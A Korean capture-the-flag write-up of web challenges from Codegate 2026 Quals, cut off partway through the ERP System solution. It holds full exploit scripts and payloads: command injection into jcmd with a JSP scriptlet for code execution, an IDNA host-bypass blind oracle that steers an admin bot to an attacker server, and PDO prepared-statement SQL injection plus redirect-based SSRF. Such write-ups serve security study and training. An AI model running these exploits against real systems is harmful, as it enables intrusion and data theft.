---
layout: post
title: Codegate CTF 2026 Quals Write-up
description: CTF Write-up
tags: Codegate CTF 2026 Quals
category: ctf
---
    
# Codegate CTF 2026 Quals       

## 대회 일정   

**2026-03-28 09:00 ~ 2026-03-28 24:00**   

## 대회 후기    
    
RubiyaLab Expeditions 팀으로 Codegate CTF에 참여하였습니다.   
저희 팀은 웹 5문제 중 5문제를 모두 해결하였고, 각 문제에 대한 Write-Up을 작성하였습니다.       
        
## Writeup

- <a href="#Juice-of-Apple-Vegetable-Apricot">Juice of Apple, Vegetable, Apricot</a>
- <a href="#RelayDesk">RelayDesk</a>
- <a href="#ERP-system">ERP system</a>
- <a href="#Memo">Memo</a>
- <a href="#Sealed_Board">Sealed Board</a>     
     

<a id="Juice-of-Apple-Vegetable-Apricot"></a>    

## Juice of Apple, Vegetable, Apricot

`jcmd` 명령어를 래핑하여 JVM 상태를 조회하는 API를 제공하며, 최종 목표는 서버에서 `/readflag` SUID 바이너리를 실행하여 플래그를 획득하는 형태였습니다.

### 1. Command Injection in StatusServlet

`/api/status` 엔드포인트를 처리하는 `StatusServlet`에서 `pid` 파라미터를 `jcmd` 명령어에 그대로 포함합니다. 

```java
// StatusServlet.java
public class StatusServlet extends HttpServlet {
    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp)
            throws ServletException, IOException {

        if (InputValidator.hasUnsafeParams(req)) {
            resp.sendError(500);
            return;
        }

        String pid = req.getParameter("pid");
        if (pid == null || pid.isEmpty()) {
            resp.sendError(500);
            return;
        }

        String cmd = "jcmd " + pid + " VM.version";
        Process p = Runtime.getRuntime().exec(cmd);
        // ...
    }
}
```

`InputValidator`를 통해 Bash 메타 문자를 필터링하고 있지만, **스페이스(whitespace)를 허용**하고 있습니다.

```java
// InputValidator.java
public class InputValidator {
    private static final String BASH_SPECIAL = ";|&$`\\!(){}[]<>*?~^'\"";

    public static boolean containsBashSpecial(String value) {
        for (int i = 0; i < value.length(); i++) {
            if (BASH_SPECIAL.indexOf(value.charAt(i)) >= 0) return true;
        }
        return false;
    }

    public static boolean hasUnsafeParams(HttpServletRequest req) {
        Enumeration<String> paramNames = req.getParameterNames();
        while (paramNames.hasMoreElements()) {
            String value = req.getParameter(paramNames.nextElement());
            if (value != null && containsBashSpecial(value)) return true;
        }
        return false;
    }
}
```

`Runtime.getRuntime().exec(cmd)`는 문자열을 공백 기준으로 분리하여 실행하므로, `pid` 값에 스페이스를 포함시키면 `jcmd`에 추가로 명령어를 삽입할 수 있습니다.     
    
`pid=1 JFR.start filename=/tmp/test.jfr` 파라미터 값 전달 시, 실제 실행되는 명령은 다음과 같습니다. 

```bash
jcmd 1 JFR.start filename=/tmp/test.jfr VM.version
```

### 2. JFR을 이용한 임의 파일 쓰기

JFR(Java Flight Recorder)의 `JFR.start` 서브커맨드는 `filename` 옵션으로 레코딩 파일의 저장 경로를 지정할 수 있습니다. Dockerfile을 확인하면, `/WEB-INF/views/` 디렉토리에 쓰기 권한이 부여되어 있었습니다.

```dockerfile
RUN useradd -r -s /usr/sbin/nologin ctf \
    && chmod 1777 work temp logs webapps/ROOT/WEB-INF/views

USER ctf
```

따라서, `filename`을 `/usr/local/tomcat/webapps/ROOT/WEB-INF/views/<name>.jsp`로 지정하면 JFR 레코딩 파일을 JSP 파일로 저장할 수 있습니다.

### 3. JFR 레코딩에 JSP 코드 삽입

JFR 레코딩에 `exceptions=all` 옵션을 추가하면, 레코딩 중 발생하는 모든 예외 정보가 JFR 파일에 기록됩니다. 존재하지 않는 경로로 요청을 보내면 404 예외가 발생하며, **요청 경로가 에러 메시지에 포함**됩니다.  
    
```
<%=Runtime.getRuntime().exec((char)47+"readflag").inputReader().readLine()%>.jsp
```

위 경로로 요청을 보내면 404 에러가 발생하고, 에러 메시지에 JSP 코드가 포함된 채로 JFR 파일에 기록됩니다.

### 4. UrlFilenameViewController를 통한 JSP 실행

`dispatcher-servlet.xml`에 `UrlFilenameViewController`가 `/**` 패턴으로 매핑되어 있었고, `InternalResourceViewResolver`가 `/WEB-INF/views/` prefix와 `.jsp` suffix로 설정되어 있었습니다.

```xml
<!-- dispatcher-servlet.xml -->
<bean class="org.springframework.web.servlet.view.InternalResourceViewResolver">
    <property name="prefix" value="/WEB-INF/views/" />
    <property name="suffix" value=".jsp" />
</bean>

<bean class="org.springframework.web.servlet.handler.SimpleUrlHandlerMapping">
    <property name="order" value="2" />
    <property name="mappings">
        <props>
            <prop key="/**">urlFilenameController</prop>
        </props>
    </property>
</bean>

<bean id="urlFilenameController"
      class="org.springframework.web.servlet.mvc.UrlFilenameViewController" />
```

또한, `web.xml`에서 `*.jsp` 요청이 dispatcher 서블릿으로, `/WEB-INF/views/*` 경로는 JSP 엔진으로 매핑되어 있었습니다.

```xml
<!-- web.xml -->
<servlet-mapping>
    <servlet-name>dispatcher</servlet-name>
    <url-pattern>*.jsp</url-pattern>
</servlet-mapping>

<servlet-mapping>
    <servlet-name>jsp</servlet-name>
    <url-pattern>/WEB-INF/views/*</url-pattern>
</servlet-mapping>
```

따라서, `/<name>.jsp`로 요청을 보내면 `UrlFilenameViewController`가 이를 `/WEB-INF/views/<name>.jsp` 뷰로 해석하고, JSP 엔진이 해당 파일을 실행합니다. JFR 파일에 포함된 JSP 코드가 실행되어 `/readflag` 바이너리의 출력(플래그)을 응답에 포함시킵니다.

### 공격 흐름

1. `/api/processes`에서 Tomcat(Bootstrap) PID 확인   
2. `/api/status?pid=<pid> JFR.start duration=4s filename=<views>/<name>.jsp settings=profile exceptions=all`로 JFR 레코딩 시작 (Command Injection)    
3. JSP scriptlet이 포함된 경로(`<%=Runtime.getRuntime().exec(...)%>.jsp`)로 요청하여 예외 발생 → JFR에 JSP 코드 삽입   
4. JFR 레코딩 종료 후, `/<name>.jsp`로 요청 → JSP 엔진이 JFR 파일 내 JSP 코드 실행 → `/readflag` RCE    
     
### Exploit Code

```python
import re
import sys
import time
import uuid
from urllib.parse import quote

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:7777"
FLAG_RE = re.compile(rb"codegate2026\{[^}\r\n\x00]+\}")

# JSP scriptlet that executes /readflag and reads the output
TRIGGER_PATH = '<%=Runtime.getRuntime().exec((char)47+"readflag").inputReader().readLine()%>.jsp'

def get_pid(s):
    """Get Tomcat (Bootstrap) PID via /api/processes."""
    r = s.get(f"{TARGET}/api/processes", timeout=5)
    for proc in r.json():
        if "Bootstrap" in str(proc.get("name", "")):
            return str(proc["pid"])
    return "1"


def exploit(s):
    pid = get_pid(s)
    jsp_name = uuid.uuid4().hex[:10]
    jsp_path = f"/usr/local/tomcat/webapps/ROOT/WEB-INF/views/{jsp_name}.jsp"
    duration = 4

    # Step 1: Inject JFR.start via pid parameter to write a .jsp file
    injected_pid = f"{pid} JFR.start duration={duration}s filename={jsp_path} settings=profile exceptions=all"
    r = s.get(f"{TARGET}/api/status", params={"pid": injected_pid}, timeout=5)
    if "Started recording" not in r.text:
        print(f"[-] JFR start failed: {r.text[:200]}")
        return None
    print(f"[+] JFR recording started -> {jsp_name}.jsp")

    # Step 2: Trigger an exception containing JSP scriptlet code
    encoded = quote(TRIGGER_PATH, safe="")
    s.get(f"{TARGET}/{encoded}", timeout=5)
    print("[+] Triggered exception with scriptlet payload")

    # Step 3: Wait for JFR recording to finish and fetch the JSP
    time.sleep(duration + 2)
    for i in range(5):
        r = s.get(f"{TARGET}/{jsp_name}.jsp", timeout=5)
        m = FLAG_RE.search(r.content)
        if m:
            return m.group(0).decode()
        print(f"[*] Attempt {i+1}: status={r.status_code}, no flag yet")
        time.sleep(1.5)

    return None


def main():
    print(f"[*] Target: {TARGET}")
    s = requests.Session()

    # Wait for jcmd to be ready
    for _ in range(60):
        try:
            r = s.get(f"{TARGET}/api/status", params={"pid": "1"}, timeout=5)
            if r.status_code == 200 and "OpenJDK" in r.text:
                print("[+] jcmd is ready")
                break
        except Exception:
            pass
        time.sleep(3)
    else:
        print("[-] Timeout waiting for jcmd")
        return 1

    # Try multiple attempts
    for attempt in range(5):
        print(f"\n[*] Attempt {attempt + 1}/5")
        flag = exploit(s)
        if flag:
            print(f"\n[!] FLAG: {flag}")
            return 0
        time.sleep(2)

    print("\n[-] Failed to get flag")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

### Flag    
```
codegate2026{b404fe64a946c421243371e596ea6e859cb3406f28b469323b8337c96260c82431a77f1116e14f16fbdfc8132cf362d880f714dd2808c4249a9c769eae64170cdb88db}
```
    
    
<a id="RelayDesk"></a>    
     
## RelayDesk

Go 기반의 멀티서비스 지원 티켓 시스템으로, API / Renderer / Worker / Admin-Bot 4개 서비스와 PostgreSQL, Redis로 구성되어 있습니다. 플래그는 `/run/relaydesk/workspace-context` 파일에 저장되며, workspace archive의 4-gram sliding window oracle을 통해 한 글자씩 추출할 수 있습니다.    

**핵심 취약점**: IDNA 호환 문자(`。` U+3002)를 이용한 review link authority bypass + CSP `frame-src` wildcard를 통해 admin-bot을 공격자 서버로 유도하고, workspace asset slot endpoint를 blind oracle로 활용하여 플래그를 복원할 수 있습니다.

### 서비스 아키텍처 

```
Client → API(:8080) → PostgreSQL / Redis
                    ↓
               Worker (mail_jobs polling)
                    ↓
              mail_messages 생성
                    ↓
           Admin-Bot (inbox polling)
                    ↓
         Renderer(:8081) iframe 렌더링
                    ↓
        review link iframe → postMessage
                    ↓
     /mail/open → workspace visit grant 발급
                    ↓
     /mail/queue/resume → /mail/queue/assets (oracle)
```

### 1. Workspace Context와 4-gram Archive

`db/seed.sh`에서 플래그가 포함된 workspace context를 생성합니다.

```bash
WORKSPACE_CONTEXT="analyst handoff export codegate2026{FAKE_FLAG}"
printf '%s\n' "${WORKSPACE_CONTEXT}" > "${WORKSPACE_CONTEXT_FILE}"
```

이 문자열은 `workspace.NewArchive()`에서 4글자 sliding window로 분해되어 fragment set으로 저장됩니다.

```go
// internal/workspace/archive.go
const archiveWindowSize = 4

func NewArchive(raw string) Archive {
    normalized := NormalizeQuery(raw)
    out := Archive{normalized: normalized, fragments: map[string]struct{}{}}
    for start := 0; start+archiveWindowSize <= len(normalized); start++ {
        fragment := NormalizeQuery(normalized[start : start+archiveWindowSize])
        out.fragments[fragment] = struct{}{}
    }
    return out
}
  
func (a Archive) HasFragment(query string) bool {
    query = NormalizeQuery(query)
    if len(query) != archiveWindowSize {
        return false
    }
    _, ok := a.fragments[query]
    return ok
}
```

`/mail/queue/assets/{resumeRef}/{slot}.js` 엔드포인트가 `HasFragment(query)`의 결과에 따라 200/404를 반환하므로, 이를 blind oracle로 활용할 수 있습니다.

```go
// cmd/api/main.go - handleQueueAsset
func (s *server) handleQueueAsset(w http.ResponseWriter, r *http.Request) {
    resumeRef := workspace.NormalizeRef(chi.URLParam(r, "resumeRef"))
    slot := workspace.NormalizeSlot(chi.URLParam(r, "slot"))
    visitToken := workspace.NormalizeVisitToken(r.URL.Query().Get("rv"))
    query := workspace.NormalizeQuery(r.URL.Query().Get("q"))
    bucket := workspace.NormalizeBucket(r.URL.Query().Get("bucket"))

    if workspace.AssetSlot(resumeRef, query, bucket, visitToken) != slot {
        http.NotFound(w, r)
        return
    }
    ok, err := s.consumeWorkspaceVisit(r.Context(), resumeRef, visitToken)
    if err != nil || !ok {
        http.NotFound(w, r)
        return
    }
    if !s.archive.HasFragment(query) {  // ← oracle: 4-gram 존재 여부
        http.NotFound(w, r)
        return
    }
    w.Header().Set("Content-Type", "application/javascript; charset=utf-8")
    _, _ = io.WriteString(w, `window._relaydeskWorkspaceAsset=(window.__relaydeskWorkspaceAsset||0)+1;`)
}
```

oracle을 사용하려면 유효한 `resumeRef`(wid)와 `visitToken`(rv)이 필요합니다. 이는 admin-bot이 workspace를 방문할 때 발급됩니다.

### 2. IDNA Bypass를 통한 Review Link 조작

review link의 authority 검증은 `canonicalizeEdgeAuthority()`에서 수행됩니다.  

```go
// internal/handoff/handoff.go
func canonicalizeEdgeAuthority(raw string) (string, bool) {
    raw = strings.TrimSpace(raw)
    if i := strings.LastIndex(raw, "@"); i >= 0 {
        raw = raw[i+1:]
    }
    decoded := collapseEscapedHost(raw)
    usedDecode := decoded != raw
    raw = strings.NewReplacer("。", ".", "．", ".", "｡", ".").Replace(decoded)
    usedCompatDot := raw != decoded
    compat := false
    if i := strings.IndexByte(raw, '['); i >= 0 {
        if usedDecode && usedCompatDot && i > 0 && raw[i-1] == '.' {
            raw = raw[:i]  // ← IPv6 bracket 이전까지만 authority로 사용
            compat = true
        }
    }
    if i := strings.IndexByte(raw, ':'); i >= 0 {
        raw = raw[:i]  // port 제거
    }
    // IDNA 정규화 후 반환
    ascii, err := idna.Lookup.ToASCII(strings.ToLower(raw))
    // ...
    return strings.Trim(b.String(), "."), compat
}
```

핵심은 `。`(U+3002, Ideographic Full Stop)가 `.`으로 치환된다는 점입니다. 다음 URL을 구성하면:

```
http://brief.relaydesk.local%E3%80%82[::ffff:ATTACKER_IP]:PORT/notes/TASK_ID
```

**Edge reference 검증 시**: `%E3%80%82`가 URL-unescape되어 `。`가 되고, `.`으로 치환되면 `brief.relaydesk.local.[::ffff:...]` → `[` 앞에서 잘려 authority가 `brief.relaydesk.local`이 됩니다. 즉, `ReferencePortalHost()`의 기대값과 일치하므로 검증을 통과합니다.

**Delivery reference 검증 시** (`url.Parse` 사용): Go 표준 라이브러리는 `%E3%80%82`를 도메인의 일부로 해석하여 전혀 다른 authority를 반환합니다. `edgeRef.Authority != deliveryRef.Authority` 조건도 만족합니다.

**실제 브라우저 동작**: Chromium은 `%E3%80%82`를 `.`으로 정규화하므로 `[::ffff:ATTACKER_IP]:PORT`를 host로 인식하여 공격자 서버에 접속하게 됩니다.

### 3. CSP frame-src Wildcard

Renderer의 CSP에서 `frame-src`는 portal origin의 port가 있으면 `scheme://*:port`로 설정됩니다.

```go
// cmd/renderer/main.go
func rendererCSP(nonce, portalOrigin string) string {
	frameSrc := "frame-src 'none'; child-src 'none'"
	if portalOrigin != "" {
		frameSrc = "frame-src " + frameSourceForPortal(portalOrigin) + "; child-src " + frameSourceForPortal(portalOrigin)
	}
	return "default-src 'none'; script-src 'nonce-" + nonce + "'; img-src 'self'; connect-src 'self'; " +
		frameSrc + "; worker-src 'none'; object-src 'none'; form-action 'none'; base-uri 'none'"
}

func frameSourceForPortal(portalOrigin string) string {
    parsed, err := url.Parse(portalOrigin)
    if err != nil {
        return "'none'"
    }
    scheme := parsed.Scheme
    if port := parsed.Port(); port != "" {
        return scheme + "://*:" + port  // ← 모든 호스트 허용
    }
    return scheme + ":"
}
```

portal origin에 port가 존재할 경우, CSP가 모든 호스트의 iframe을 허용하게 됩니다.   

### 4. Renderer의 Iframe 생성 조건

```javascript
// cmd/renderer/main.go - mailTemplate
if (
  messageState &&
  messageState.link &&
  messageState.portal_origin &&
  messageState.mode === 'inline' &&
  messageState.thread_id === expectedThreadKey &&
  messageState.resume_path &&
  hasRequiredTags(messageState)
) {
  reviewFrame = document.createElement('iframe');
  reviewFrame.src = String(messageState.link);
  // ...
}
```

조건을 만족시키려면 ticket의 HTML body에 다음 구조의 action card를 삽입해야 합니다:

```html
<section class="message-card">
  <a class="summary-link"
     href="REVIEW_LINK"
     data-mode="inline"
     data-tags="summary,activity,notes"
     data-thread-id="THREAD_ID">x</a>
</section>
```

이 HTML은 `continuation.ExtractActionCard()`에 의해 파싱되어 `automation_context`로 저장됩니다.

```go
// internal/continuation/continuation.go
func isReferenceContainer(tag string, attrs map[string]string) bool {
    if tag != "section" && tag != "div" && tag != "article" {
		return false
	}
	layout := strings.ToLower(strings.TrimSpace(firstAttr(attrs, "data-layout", "data-template")))
	if layout == "compact" || layout == "summary" || layout == "digest" {
		return true
	}
    className := attrValue(attrs, "class")
    return hasAnyClassToken(className, "message-summary", "message-panel","queue-summary", "message-card")
}
```

### 5. Admin-Bot 동작 흐름

```javascript
// admin-bot/bot.mjs
async function reviewInboxItem(browser, inboxID) {
  // ...
  await mailPage.goto(`${APP}/mail/view/${inboxID}`, { waitUntil: 'domcontentloaded' });
  const navigatedAway = await mailPage.waitForURL(
    (url) => !url.pathname.startsWith('/mail/view/'),
    { timeout: NAVIGATION_TIMEOUT_MS }
  ).then(() => true).catch(() => false);
  // ...
}
```

Bot이 `/mail/view/{id}`를 방문하면:
1. API가 Renderer iframe을 포함한 페이지 반환
2. Renderer가 review link를 iframe으로 로드 (공격자 서버)
3. 공격자 서버가 `relaydesk:resume-ready` postMessage 전송
4. Renderer가 `relaydesk:open-linked-workspace` postMessage를 parent로 전송
5. Parent가 `/mail/open/{messageID}?sig=...`을 호출하여 workspace URL 획득
6. Bot이 workspace URL로 네비게이션 → URL에 `wid`와 `rv` 파라미터 포함
7. 공격자 서버가 `wid`/`rv`를 수신하여 oracle query 수행

### 6. 공격 흐름

#### Seed Ticket 생성

`handoff+digest+managed` 프로필로 workspace 기능을 활성화하는 seed ticket을 생성합니다.

```python
PROFILE = {
    "workspace": {"locale": "digest", "segment": "managed"},
    "channels": [{"kind": "mail", "target": "case-notes@relaydesk.local", "label": "thread"}],
}
```

ticket이 `awaiting_reply` 상태가 될 때까지 polling합니다.

#### Followup Ticket으로 Oracle Probe 전송

각 4-gram fragment마다 followup ticket을 생성합니다. HTML body에 IDNA bypass review link를 포함시킵니다.

```python
link = f"http://brief.relaydesk.local%E3%80%82[{MAPPED_IP}]:{PUBLIC_PORT}/notes/{tid}"
html = (
    f'<section class="message-card">'
    f'<a class="summary-link" href="{link}" data-mode="inline" '
    f'data-tags="summary,activity,notes" data-thread-id="{THREAD_ID}">x</a>'
    f'</section>'
)
```

#### Oracle 응답 수신 및 판정

공격자의 HTTP 서버가 bot의 요청에서 `wid`/`rv`를 추출하고, `AssetSlot` 해시를 계산하여 `/mail/queue/assets/` 엔드포인트에 요청합니다.

```python
slot = fnv1a32(f"{wid}|{task['fragment']}|{task['bucket']}|{rv}")
url = f"{BASE_URL}/mail/queue/assets/{wid}/{slot}.js"
r = http_session.get(url, params={"q": task["fragment"], "bucket": task["bucket"], "rv": rv})
task["result"] = (r.status_code == 200)  # 200이면 fragment 존재
```

#### 플래그 복원

`codegate2026{` 접미사 3글자부터 시작하여, 매 depth마다 가능한 hex 문자를 붙여 4-gram 존재 여부를 테스트합니다.    
    
존재하는 branch만 확장하여 최종적으로 전체 플래그를 복원합니다.   

### Exploit Code

```python
"""RelayDesk CTF Exploit — Blind 4-gram oracle to extract flag from workspace-context."""

import http.server, socket, threading, time, uuid
from urllib.parse import parse_qs, urlparse
import requests

# ─── Config ───
BASE_URL        = "http://3.35.23.4:18080"
PUBLIC_IPV4     = "3.39.25.30"
PUBLIC_PORT     = 8888
LISTEN_PORT     = 8888
SUBMITTER       = "attacker@example.com"
FLAG_PREFIX     = "codegate2026{"
HEX_LEN         = 24
HEX_ALPHA       = "0123456789abcdef"

# ─── Helpers ───
def fnv1a32(s):
    h = 0x811C9DC5
    for b in s.encode():
        h = ((h ^ b) * 0x01000193) & 0xFFFFFFFF
    return f"{h:08x}"

def ip_mapped(ip):
    import ipaddress
    p = ipaddress.IPv4Address(ip).packed
    return f"::ffff:{(p[0]<<8)|p[1]:x}:{(p[2]<<8)|p[3]:x}"

MAPPED_IP = ip_mapped(PUBLIC_IPV4)
SUBJECT   = f"relay-{uuid.uuid4().hex[:8]}"
THREAD_ID = SUBJECT.lower()
PROFILE   = {
    "workspace": {"locale": "digest", "segment": "managed"},
    "channels": [{"kind": "mail", "target": "case-notes@relaydesk.local", "label": "thread"}],
}

http_session = requests.Session()
tasks = {}

# ─── Oracle HTTP Server ───
def start_server():
    def handle(handler):
        parsed = urlparse(handler.path)
        parts = [p for p in parsed.path.split("/") if p]
        qs = parse_qs(parsed.query)
        task = tasks.get(parts[1]) if len(parts) >= 2 and parts[0] == "notes" else None

        if task and not task["event"].is_set():
            wid = qs.get("wid", [""])[0]
            rv  = qs.get("rv", [""])[0]
            if wid and rv:
                slot = fnv1a32(f"{wid}|{task['fragment']}|{task['bucket']}|{rv}")
                url = f"{BASE_URL}/mail/queue/assets/{wid}/{slot}.js"
                r = http_session.get(url, params={"q": task["fragment"], "bucket": task["bucket"], "rv": rv}, timeout=15)
                task["result"] = (r.status_code == 200)
                task["event"].set()

        body = b"<!doctype html><script>try{parent.postMessage({type:'relaydesk:resume-ready'},'*')}catch(e){}</script>"
        handler.send_response(200)
        handler.send_header("Content-Type", "text/html")
        handler.send_header("Content-Length", str(len(body)))
        handler.end_headers()
        handler.wfile.write(body)

    class H(http.server.BaseHTTPRequestHandler):
        do_GET = lambda self: handle(self)
        log_message = lambda *_: None

    class S(http.server.ThreadingHTTPServer):
        address_family = socket.AF_INET6
        daemon_threads = True
        def server_bind(self):
            try: self.socket.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
            except: pass
            super().server_bind()

    srv = S(("::", LISTEN_PORT), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv

# ─── Ticket Operations ───
def sync_and_seed():
    http_session.post(f"{BASE_URL}/api/v1/support/profile/sync", json={
        "submitter_email": SUBMITTER, "subject": SUBJECT,
        "body_html": "<p>seed</p>", "body_text": "seed", **PROFILE
    }).raise_for_status()

    r = http_session.post(f"{BASE_URL}/api/v1/support/tickets", json={
        "submitter_email": SUBMITTER, "subject": SUBJECT,
        "body_html": "<p>seed</p>", "body_text": "seed",
    })
    r.raise_for_status()
    pid = r.json()["ticket_id"]

    for _ in range(120):
        s = http_session.get(f"{BASE_URL}/api/v1/support/tickets/{pid}/status").json().get("status")
        if s in ("awaiting_reply", "conversation_linked"):
            print(f"[+] seed ready: {pid}")
            return pid
        time.sleep(0.25)
    raise TimeoutError("seed ticket never ready")

def submit_probe(fragment):
    tid = uuid.uuid4().hex
    bucket = "b" + tid[:11]
    tasks[tid] = {"fragment": fragment, "bucket": bucket, "event": threading.Event(), "result": None}

    link = f"http://brief.relaydesk.local%E3%80%82[{MAPPED_IP}]:{PUBLIC_PORT}/notes/{tid}"
    html = (
        f'<section class="message-card">'
        f'<a class="summary-link" href="{link}" data-mode="inline" '
        f'data-tags="summary,activity,notes" data-thread-id="{THREAD_ID}">x</a>'
        f'</section>'
    )
    http_session.post(f"{BASE_URL}/api/v1/support/tickets", json={
        "submitter_email": SUBMITTER, "subject": SUBJECT,
        "body_html": html, "body_text": fragment,
    }).raise_for_status()
    return tasks[tid]

# ─── Oracle Query ───
def query(fragments):
    probes = []
    for f in dict.fromkeys(fragments):
        probes.append(submit_probe(f))
        time.sleep(0.03)
    results = {}
    for p in probes:
        p["event"].wait(timeout=45)
        results[p["fragment"]] = p["result"]
    return results

cache = {}

def solve():
    total_depth = HEX_LEN + 1
    branches = [(FLAG_PREFIX[-3:], "")]

    for depth in range(total_depth):
        alpha = "}" if depth == total_depth - 1 else HEX_ALPHA
        candidates = {}
        for i, (suffix, _) in enumerate(branches):
            for c in alpha:
                frag = suffix + c
                if frag not in candidates:
                    candidates[frag] = []
                candidates[frag].append((i, c))

        to_query = [f for f in candidates if f not in cache]
        if to_query:
            cache.update(query(to_query))

        next_branches = []
        for i, (suffix, built) in enumerate(branches):
            for c in alpha:
                frag = suffix + c
                if cache.get(frag):
                    next_branches.append((frag[-3:], built + c))
        branches = next_branches
        print(f"  depth {depth+1}/{total_depth}: {len(branches)} branch(es)")

        if not branches:
            raise RuntimeError(f"no surviving branches at depth {depth+1}")

    if len(branches) != 1:
        raise RuntimeError(f"expected 1 solution, got {len(branches)}")
    return FLAG_PREFIX + branches[0][1]

# ─── Main ───
if __name__ == "__main__":
    srv = start_server()
    print(f"[*] oracle listener on :{LISTEN_PORT}")
    try:
        sync_and_seed()
        flag = solve()
        print(f"[+] FLAG: {flag}")
    finally:
        srv.shutdown()
```

### Flag

```
codegate2026{f46e201da62830c0f777855b}
```

---   
      
<a id="ERP-System"></a>            

## ERP System

PHP 8.4 + Apache + MySQL 8.0.45 기반의 ERP 시스템입니다. 플래그는 `/secret/secret_N` 파일에 한 글자씩 저장되어 있습니다.

제공된 계정: `mkim:erp123` (일반 유저 10개), `admin:UNKNOWN`

공격 체인은 다음과 같습니다:
1. SQL Injection으로 admin 비밀번호 추출
2. admin 세션으로 `hash.php` 접근
3. SSRF(DNS rebinding)로 localhost 접근 제한 우회
4. php://filter chain oracle로 `/secret/secret_N` 파일 한 글자씩 leak
5. sha256 brute-force로 플래그 복원
    
### 1. db.php    
         
`db.php`를 보면, `PDO` 객체를 생성하여 DB 연결을 하는 것으로 보입니다.  
    
```php
<?php
$dbHost = getenv('DB_HOST') ?: 'db';
$dbName = getenv('DB_NAME') ?: 'mydb';
$dbUser = getenv('DB_USER') ?: 'root';
$dbPass = getenv('DB_PASSWORD') ?: 'root';

$dsn = sprintf('mysql:host=%s;dbname=%s;charset=utf8mb4', $dbHost, $dbName);
$pdo = new PDO(
    $dsn,
    $dbUser,
    $dbPass,
);
?>
```    

### 2. index.php - SQL Injection

`col` 파라미터에 백틱이 포함될 경우, 백틱 이스케이핑이 수행됩니다.   

```php
$colParam = $_GET['col'] ?? null;
$nameParam = $_GET['name'] ?? null;

$selectColumns = $colParam
    ? '`' . str_replace('`', '``', $colParam) . '`'
    : 'full_name, department, position, salary, email';
```

이후, `$selectColumns` 값은 쿼리에 column 부분으로 들어갑니다.   

```php
$stmt = $pdo->prepare("SELECT $selectColumns FROM employees WHERE full_name = ?");
$stmt->execute([$nameParam]);
```   
     
위 Prepared Statement 구문은 일반적으로 안전해보이지만, PDO SQL 파서 과정에서 문제가 존재하여 우회가 발생합니다.   
    
PDO는 완전한 SQL 파서 방식이 아닌 placeholder(?)만 찾는 Tokenizer를 사용합니다. 
    
위와 같은 유형의 SQL 쿼리문에서 column 부분에 `\?#\x00` 값을 전달할 경우, 삽입된 `?` 문자를 바인딩 파라미터로 인식하고 ` FROM employees WHERE full_name = ?` 쿼리문을 주석으로 인식하여 SQL Injection이 가능하게 됩니다.  
     
[참고] https://slcyber.io/research-center/a-novel-technique-for-sql-injection-in-pdos-prepared-statements/      
          
그리하여, 아래 요청을 통해 admin의 비밀번호를 추출할 수 있습니다. 

```
GET /index.php?col=\?#\x00&download=1&name=x` FROM (SELECT HEX(password) AS `'x` FROM users WHERE is_admin=1 LIMIT 1)y;#
```   
    
### 3. hash.php - SSRF

admin 전용 엔드포인트로, 관리자 여부를 확인합니다. 

```php
if (!$_SESSION['is_admin']) {
    die("Error: You are not authorized to access this page!");
}
```   
     
`$filter`, `$resource` 파라미터를 받아 `php://filter`를 적용한 뒤 `file_get_contents`로 내용을 가져옵니다.       

필터 정규식은 `/^[a-zA-Z0-9.|_-]+$/`로, `convert.base64-encode`, `convert.iconv.X.Y`, `string.rot13` 등 다양한 php 내장 필터를 사용할 수 있습니다.     
    
단, `gethostbyname()` 함수를 통해 호스트 IPv4 값이 로컬 IP 인지 확인합니다. 하지만, 외부 HTTP redirect 서버 (`httpbin.org/redirect-to`)를 활용하여 SSRF가 가능합니다.     
     
- `resource`에 외부 URL을 전달 → IP 검증 통과
- 해당 URL이 `http://127.0.0.1/secret.php?...`로 redirect
- `file_get_contents`가 redirect를 따라가 localhost의 `secret.php`에 접근     
       
```php
$filter = $_GET['filter'] ?? '';
$resource = $_GET['resource'] ?? '';

if($filter == '' || $resource == '') {
    die("Usage: ?filter=filter&resource=resource");
}

if (!preg_match('/^[a-zA-Z0-9.|_-]+$/', $filter)) {
    die("Error: Invalid characters or syntax found.");
}

$parsed = parse_url($resource);

if ($parsed === false || !isset($parsed['scheme']) || !isset($parsed['host'])) {
    die("Error: Invalid URL format or missing scheme/host.");
}

$scheme = $parsed['scheme'];
$host = $parsed['host'];

if (strtolower($scheme) !== 'http') {
    die("Error: Only valid HTTP URLs are allowed.");
}

$ip = gethostbyname($host);

if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
    die("Error: Access to local/private network is prohibited.");
}

$target = "php://filter/read=" . $filter . "|hash.sha256" . "/resource=" . $resource;

$content = file_get_contents($target);

echo $content;
```  
     
### 4. secret.php - Localhost Only Flag Reader

`127.0.0.1`에서만 접근 가능하며, `/secret/secret_N` 파일을 읽습니다.   
     
`/secret/secret_N` 파일에는 플래그가 한 글자씩 개별 파일에 저장되어 있어 이를 알아내면 플래그를 획득할 수 있습니다. 
    
```bash
SECRET="codegate2026{fake_flag}"
for ((i=0; i<${#SECRET}; i++)); do
    echo -n "${SECRET:i:1}" > /secret/secret_$i
done
```     
    
```php
$ip = $_SERVER['REMOTE_ADDR'];

if($ip != '127.0.0.1') {
    die("Error: You are not authorized to access this page!");
}

$target = "php://filter/read=" . $filter . "/resource=" . "/secret/secret_" . $index;
$content = file_get_contents($target);
$salt = bin2hex(random_bytes(16));
echo "Secret: " . $content . "/" . $index . "/" . $salt;
```

단, 랜덤 솔트가 추가되므로, `hash.php`에서 sha256을 거친 결과로는 직접적인 역산이 불가능합니다.    
    
하지만, `convert.iconv*`를 반복하고 앞에 dechunk를 남겨두어 OOM(Out of Memory) 오류가 발생하는 것을 오라클로 활용하여 한 글자씩 알아낼 수 있습니다.  

### Exploit Code   
     
```python
#!/usr/bin/env python3
import argparse, base64, sys, requests
from urllib.parse import quote

sys.path.insert(0, "./php_filter_chains_oracle_exploit")
from filters_chain_oracle.core.bruteforcer import Bruteforcer

REDIR = "http://httpbin.org/redirect-to"


def sqli_admin_pw(url):
    s = requests.Session()
    s.post(f"{url}/login.php", data={"username": "mkim", "password": "erp123"}, allow_redirects=False)
    r = s.get(f"{url}/index.php", params={
        "col": "\\?#\x00", "download": "1",
        "name": "x` FROM (SELECT HEX(password) AS `'x` FROM users WHERE is_admin=1 LIMIT 1)y;#",
    })
    return bytes.fromhex(r.text.strip()).decode()


